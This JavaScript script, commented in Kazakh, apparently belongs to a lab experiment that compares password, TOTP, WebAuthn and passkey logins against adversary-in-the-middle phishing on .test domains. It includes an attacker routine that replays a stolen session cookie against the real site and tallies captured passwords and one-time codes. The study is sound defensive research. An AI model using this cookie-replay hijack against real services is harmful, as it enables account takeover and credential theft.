// E1. AitM фишинг: құрбан ұқсас доменде (auth-sapar.test) кіреді, шабуылдаушы ұсталған
// сессия cookie-імен нақты сайтқа (auth.sapar.test) кіруге тырысады.
// ATT&CK: T1566.002 (Spearphishing Link), T1557 (Adversary-in-the-Middle), T1539 (Steal Web Session Cookie)
const { newVictim, closeBrowser, flows, randUser } = require('../lib/browser');
const { REAL, PHISH, jar, request, testApi, loot, clearLoot } = require('../lib/http');
const { SERIES, hardeningMode, save, reset, clearLimits, groupSummary } = require('./common');

const N = Number(process.env.N || 10);
const PW = 'Passw0rd!stand';
const METHODS = ['password', 'totp', 'webauthn', 'passkey'];

// Шабуылдаушы: соңғы ұсталған sid cookie-імен нақты /home бетін ашады
async function attackerHijack(username) {
  const items = await loot();
  const cookies = items.filter((l) => l.type === 'cookie');
  const creds = items.filter((l) => l.type === 'creds');
  const last = cookies[cookies.length - 1];
  let hijacked = false;
  if (last) {
    const r = await request(jar({ sid: last.value }), 'GET', `${REAL}/home`);
    hijacked = r.status === 200 && r.text.includes(username);
  }
  return {
    hijacked,
    passwordCaptured: creds.some((c) => c.path === '/login' && c.fields.password),
    otpCaptured: creds.some((c) => c.path === '/login/totp' && c.fields.code),
  };
}

async function prepareVictim(method) {
  const v = await newVictim();
  const username = randUser('e1');
  let secret = null;
  if (method === 'password' || method === 'totp') {
    const res = await testApi('POST', '/seed', { users: [{ username, password: PW, totp: method === 'totp' }] });
    secret = res.users[0].totpSecret;
  } else {
    // Кілт нақты сайтта тіркеледі (пайдаланушы бұрын өз кілтін дұрыс доменде тіркеген)
    await flows.register(v.page, REAL, username, PW);
    await flows.enrollKey(v.page, REAL);
    await flows.logout(v.page);
  }
  return { v, username, secret };
}

async function main() {
  const mode = await hardeningMode();
  const rows = [];
  const per = Object.fromEntries(METHODS.map((m) => [m, { hijack_rate: [], password_captured_rate: [], victim_login_ok_rate: [] }]));
  for (let s = 1; s <= SERIES; s++) {
    await reset();
    for (const method of METHODS) {
      let hij = 0, pwc = 0, vok = 0;
      for (let t = 1; t <= N; t++) {
        await clearLimits();
        const { v, username, secret } = await prepareVictim(method);
        await clearLoot();
        const r = await flows.login(v.page, PHISH, username, PW, method, { secret, timeout: 6000 });
        const a = await attackerHijack(username);
        await v.close();
        hij += a.hijacked ? 1 : 0;
        pwc += a.passwordCaptured ? 1 : 0;
        vok += r.ok ? 1 : 0;
        rows.push({ series: s, trial: t, method, victim_login_ok: r.ok, password_captured: a.passwordCaptured, otp_captured: a.otpCaptured, session_hijacked: a.hijacked, ms: Math.round(r.ms), detail: r.error || '' });
      }
      per[method].hijack_rate.push(hij / N);
      per[method].password_captured_rate.push(pwc / N);
      per[method].victim_login_ok_rate.push(vok / N);
      console.log(`s${s} ${method}: hijacked ${hij}/${N}`);
    }
  }
  await closeBrowser();
  await save(mode, 'e1-phishing', rows, { n_per_series: N, groups: groupSummary(per) });
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
